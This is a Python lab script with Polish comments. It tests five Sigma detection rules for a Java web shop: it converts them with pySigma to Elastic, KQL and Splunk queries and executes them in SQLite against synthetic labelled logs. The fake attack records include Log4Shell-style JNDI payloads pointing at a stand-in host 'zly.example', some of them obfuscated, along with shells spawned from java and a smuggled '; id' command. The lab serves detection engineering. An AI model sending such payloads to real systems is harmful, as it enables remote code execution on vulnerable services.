"""Lab 27/03: pięć detekcji Sigma dla sklepu w Javie — walidacja, konwersja i wykonanie na oznaczonych logach.

Reguły: ns27_03_sigma_lab/reguly.yml (3 zwykłe, 2 korelacje z regułami pomocniczymi).
pySigma konwertuje je do Lucene/ES|QL (Elastic), KQL (Microsoft) i SPL (Splunk), a backend SQLite pozwala je WYKONAĆ lokalnie.
Logi są syntetyczne (ziarno 2703) i mają etykiety, więc lab liczy trafienia, fałszywe alarmy i pominięcia.
Pakiety instaluje do katalogu tymczasowego (LAB_TMP) i usuwa; --pakiety katalog używa gotowej instalacji.
Uruchom: python ns27_03_sigma_lab.py [--json] [--pakiety katalog]
"""
import importlib
import json
import os
import random
import shutil
import sqlite3
import subprocess
import sys
import tempfile
from datetime import datetime, timedelta, timezone
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
PAKIETY = ["pysigma==2.5.0", "pysigma-backend-sqlite==2.3.0", "pysigma-backend-elasticsearch==2.2.1", "pysigma-backend-kusto==0.4.5", "pysigma-backend-splunk==3.2.0"]
REGULY = Path(__file__).with_suffix("") / "reguly.yml"
T0 = datetime(2026, 12, 16, 8, tzinfo=timezone.utc)
KOL = ["timestamp", "zrodlo", "ParentImage", "Image", "CommandLine", "Computer", "User", "user_agent", "src_ip", "user_name", "action", "outcome", "records", "etykieta"]
GLOWNE = {"01": "shell", "02": "jndi", "03": "eksport", "05": "spraying", "08": "wejscie"}


def logi():
    R, w = random.Random(2703), []

    def d(s, zrodlo, etykieta=None, **k):
        w.append({"timestamp": (T0 + timedelta(seconds=s)).strftime("%Y-%m-%d %H:%M:%S.%f")[:-3], "zrodlo": zrodlo, "etykieta": etykieta, **k})
    for _ in range(900):
        d(R.uniform(0, 21600), "web", user_agent=R.choice(["Mozilla/5.0", "okhttp/4.12", "Java-http-client/25"]), src_ip=f"192.0.2.{R.randint(1, 250)}")
    for _ in range(500):
        d(R.uniform(0, 21600), "proc", ParentImage=R.choice(["/usr/bin/bash", "/lib/systemd/systemd"]), Image=R.choice(["/usr/bin/grep", "/usr/bin/java", "/bin/sh"]), CommandLine="zwykłe", Computer=R.choice(["sklep-api-1", "ci-01"]), User="app")
    for _ in range(700):
        blad = R.random() < 0.04
        d(R.uniform(0, 21600), "auth", action="login", outcome="failure" if blad else "success", user_name=f"u{R.randint(1, 300)}", src_ip=f"192.0.2.{R.randint(1, 250)}")
    for _ in range(120):
        d(R.uniform(0, 21600), "audit", action="customer_export", outcome="success", user_name=f"u{R.randint(1, 300)}", records=R.randint(1, 400), src_ip=f"192.0.2.{R.randint(1, 250)}")
    # legalne, podobne do ataku
    for k in range(40):
        d(600 + k * 20, "proc", ParentImage="/opt/jdk/bin/java", Image="/bin/sh", CommandLine=f"sh -c ./gradlew test --build={k}", Computer="ci-01", User="ci")
    d(300, "audit", action="customer_export", outcome="success", user_name="svc-raport", records=52000, src_ip="10.20.7.15")
    for k in range(8):                                  # osiem osób z biura po awarii: poniżej progu
        d(7000 + k * 20, "auth", action="login", outcome="failure", user_name=f"b{k}", src_ip="192.0.2.251")
    for k in range(3):                                  # literówki i sukces: poniżej progu
        d(8000 + k * 10, "auth", action="login", outcome="failure", user_name="u5", src_ip="192.0.2.5")
    d(8040, "auth", action="login", outcome="success", user_name="u5", src_ip="192.0.2.5")
    # ataki
    d(9000, "proc", "shell", ParentImage="/opt/jdk/bin/java", Image="/bin/sh", CommandLine="sh -c id", Computer="sklep-api-1", User="app")
    d(9010, "proc", "shell", ParentImage="/opt/jdk/bin/java", Image="/bin/dash", CommandLine="dash -c env", Computer="sklep-api-1", User="app")
    d(9020, "proc", "shell", ParentImage="/opt/jdk/bin/java", Image="/bin/sh", CommandLine="sh -c ./gradlew test; id", Computer="ci-01", User="ci")
    d(9100, "web", "jndi", user_agent="${jndi:ldap://zly.example/a}", src_ip="198.51.100.7")
    d(9110, "web", "jndi", user_agent="${${lower:j}ndi:ldap://zly.example/a}", src_ip="198.51.100.7")
    d(9120, "web", "jndi", user_agent="${${::-j}${::-n}di:ldap://zly.example/a}", src_ip="198.51.100.7")   # celowo poza regułą
    d(9200, "audit", "eksport", action="customer_export", outcome="success", user_name="anna", records=14200, src_ip="203.0.113.50")
    d(9210, "audit", "eksport", action="customer_export", outcome="success", user_name="svc-raport", records=52000, src_ip="203.0.113.50")
    for k in range(5):                                  # wolny eksport po 900: pojedyncze zdarzenia pod progiem
        d(9300 + k * 60, "audit", "eksport-wolny", action="customer_export", outcome="success", user_name="piotr", records=900, src_ip="203.0.113.51")
    for k in range(14):
        d(10000 + k * 15, "auth", "spraying", action="login", outcome="failure", user_name=f"s{k}", src_ip="203.0.113.60")
    for k in range(6):
        d(12000 + k * 10, "auth", "wejscie", action="login", outcome="failure", user_name="ewa", src_ip="203.0.113.70")
    d(12070, "auth", "wejscie", action="login", outcome="success", user_name="ewa", src_ip="203.0.113.70")
    # ta sama liczba błędów, ale sukces PRZED nimi: kolejność ma znaczenie
    d(13000, "auth", action="login", outcome="success", user_name="jan", src_ip="192.0.2.77")
    for k in range(5):
        d(13060 + k * 10, "auth", action="login", outcome="failure", user_name="jan", src_ip="192.0.2.77")
    return sorted(w, key=lambda x: x["timestamp"])


def main():
    wlasny = sys.argv[sys.argv.index("--pakiety") + 1] if "--pakiety" in sys.argv else None
    kat = wlasny or tempfile.mkdtemp(prefix="ns2703_", dir=os.environ.get("LAB_TMP"))
    try:
        if not wlasny:
            subprocess.run([sys.executable, "-m", "pip", "install", "-q", "--disable-pip-version-check", "--target", kat, *PAKIETY], check=True)
        wynik = licz(kat)
    finally:
        if not wlasny:
            shutil.rmtree(kat, ignore_errors=True)
    if "--json" in sys.argv:
        print(json.dumps(wynik, ensure_ascii=False))
        return
    for k, v in wynik.items():
        print(k, json.dumps(v, ensure_ascii=False, indent=1 if k in ("konwersja",) else None))


def licz(kat):
    sys.path.insert(0, kat)
    from sigma.collection import SigmaCollection
    from sigma.correlations import SigmaCorrelationRule
    from sigma.exceptions import SigmaError
    tekst = REGULY.read_text(encoding="utf-8")

    def zbior(t=tekst):
        return SigmaCollection.from_yaml(t)

    def backend(m, k):
        return getattr(importlib.import_module("sigma.backends." + m), k)()
    reg = {str(r.id)[-2:]: r.title for r in zbior().rules}

    # 1) wykonanie w SQLite
    dane = logi()
    db = sqlite3.connect(":memory:")
    db.row_factory = sqlite3.Row
    db.execute("CREATE TABLE logs(" + ",".join(f"`{k}` " + ("INTEGER" if k == "records" else "TEXT") for k in KOL) + ")")
    db.executemany(f"INSERT INTO logs VALUES({','.join('?' * len(KOL))})", [tuple(x.get(k) for k in KOL) for x in dane])
    db.create_function("regexp", 2, lambda p, x: x is not None and __import__("re").search(p, str(x)) is not None, deterministic=True)

    def wykonaj(tresc):
        b, out = backend("sqlite", "sqliteBackend"), {}
        c = zbior(tresc)
        for r in c.rules:
            b.convert_rule(r) if not isinstance(r, SigmaCorrelationRule) else b.convert_correlation_rule(r)
        for r in c.rules:
            n = str(r.id)[-2:]
            if n not in GLOWNE:
                continue
            q = r.get_conversion_result()
            wier = [x for zap in q for x in db.execute(zap)]
            if isinstance(r, SigmaCorrelationRule):
                ety, grupy = set(), set()
                for x in wier:
                    g = json.loads(x["group_keys"])
                    grupy.add(json.dumps(g, sort_keys=True))
                    ety.add(db.execute("SELECT MAX(etykieta) FROM logs WHERE src_ip=? AND timestamp BETWEEN ? AND ?", (g["src_ip"], *[
                        datetime.fromtimestamp(x[k], timezone.utc).strftime("%Y-%m-%d %H:%M:%S.%f")[:-3] for k in ("window_start", "window_end")])).fetchone()[0])
                out[n] = {"wierszy": len(wier), "grup": len(grupy), "etykiety": sorted(str(e) for e in ety)}
            else:
                ety = [x["etykieta"] for x in wier]
                cel = GLOWNE[n]
                wsz = sum(x["etykieta"] == cel for x in dane)
                out[n] = {"trafien": len(ety), "TP": ety.count(cel), "FP": sum(e != cel for e in ety), "FN": wsz - ety.count(cel)}
        return out
    wyn = wykonaj(tekst)

    # 2) warianty: bez wyjątku, zbyt szeroki wyjątek, poprawiona reguła JNDI, korelacja sumująca wolny eksport
    war = {
        "01 bez wyjątku": wykonaj(tekst.replace("rodzic and powloka and not wyjatek_ci", "rodzic and powloka"))["01"],
        "01 wyjątek na cały host": wykonaj(tekst.replace("    User: ci\n    CommandLine|re: '^sh -c \\./gradlew [A-Za-z0-9 :=._-]+$'\n", ""))["01"],
        "02 dodatkowo ${::-": wykonaj(tekst.replace("condition: wprost or ukryte", "condition: wprost or ukryte or podstawienie").replace("  condition: wprost or", "  podstawienie:\n    user_agent|contains: '${::-'\n  condition: wprost or"))["02"],
        "03 wyjątek tylko na konto": wykonaj(tekst.replace("    user_name: svc-raport\n    src_ip: 10.20.7.15\n", "    user_name: svc-raport\n"))["03"],
    }

    # 3) konwersja do innych języków
    konw = {}
    for nazwa, m, k in (("Lucene (Elastic)", "elasticsearch", "LuceneBackend"), ("ES|QL (Elastic)", "elasticsearch", "ESQLBackend"), ("KQL (Microsoft)", "kusto", "KustoBackend"), ("SPL (Splunk)", "splunk", "SplunkBackend")):
        konw[nazwa] = {}
        c = zbior()
        b = backend(m, k)
        for r in c.rules:
            n = str(r.id)[-2:]
            try:
                q = b.convert_correlation_rule(r) if isinstance(r, SigmaCorrelationRule) else b.convert_rule(r)
                if n in GLOWNE:
                    konw[nazwa][n] = {"ok": True, "zapytanie": "\n".join(str(x) for x in q)}
            except (SigmaError, NotImplementedError, AttributeError, KeyError) as e:
                if n in GLOWNE:
                    konw[nazwa][n] = {"ok": False, "blad": type(e).__name__ + ": " + str(e)[:160]}

    # 4) błędy, które wykrywa walidacja
    def blad(t):
        try:
            c = SigmaCollection.from_yaml(t)
            for r in c.rules:
                backend("sqlite", "sqliteBackend").convert_rule(r)
            return None
        except SigmaError as e:
            return type(e).__name__ + ": " + str(e)[:120]
    pierwsza = tekst.split("\n---\n")[0]
    bledy = {
        "nieznany modyfikator": blad(pierwsza.replace("ParentImage|endswith", "ParentImage|konczy")),
        "warunek z nieistniejącą nazwą": blad(pierwsza.replace("rodzic and powloka and", "rodzic and powlokka and")),
        "brak logsource": blad(pierwsza.replace("logsource:\n  category: process_creation\n  product: linux\n", "")),
        "literówka w nazwie pola": blad(pierwsza.replace("ParentImage|endswith", "ParentImge|endswith")),
    }
    db.close()
    return {"zdarzen": len(dane), "reguly": reg, "wyniki": wyn, "warianty": war, "konwersja": konw, "bledy": bledy, "pakiety": PAKIETY}


if __name__ == "__main__":
    main()
